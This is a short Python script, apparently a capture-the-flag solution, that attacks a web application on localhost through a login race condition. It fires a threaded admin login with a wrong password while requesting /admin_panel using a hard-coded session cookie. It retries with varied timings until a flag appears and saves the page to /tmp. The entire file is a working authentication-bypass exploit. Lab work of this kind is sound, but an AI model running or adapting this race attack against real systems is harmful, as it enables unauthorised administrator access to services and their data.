import http.client, threading, time, sys, re

HOST='127.0.0.1'; PORT=33001
SID='8oPDL2sLnPFeeshPftHYR_jp6JqrS4BHf8wCUNzXDU8'
COOKIE='session='+SID

def req(method, path, body=None, timeout=15):
    c=http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    h={'Cookie':COOKIE,'User-Agent':'race-test','Connection':'close'}
    if body is not None:
        h['Content-Type']='application/x-www-form-urlencoded'
    c.request(method, path, body=body, headers=h)
    r=c.getresponse()
    data=r.read().decode('utf-8','replace')
    c.close()
    return r.status, data

def reset():
    req('POST','/login','username=test&password=test')
    time.sleep(0.55)

def attempt(i, delay):
    out={}
    def login():
        out['login']=req('POST','/login','username=admin&password=test')
    t=threading.Thread(target=login)
    t.start()
    time.sleep(delay)
    out['panel']=req('GET','/admin_panel')
    t.join()
    return out

hits=0
for i in range(1, 31):
    reset()
    delay = 0.06 + (i % 6) * 0.02
    o=attempt(i, delay)
    st, body = o['panel']
    if 'flag' in body.lower() and 'Only administrator' not in body:
        hits+=1
        print('=== ATTEMPT', i, 'delay', round(delay,3), 'status', st, 'HIT ===')
        print(body[:4000])
        open('/tmp/flag_race.html','w').write(body)
        break
    else:
        print('attempt', i, 'delay', round(delay,3), 'status', st, 'len', len(body), 'admin_reject' , 'Only administrator' in body)
print('done hits=',hits)
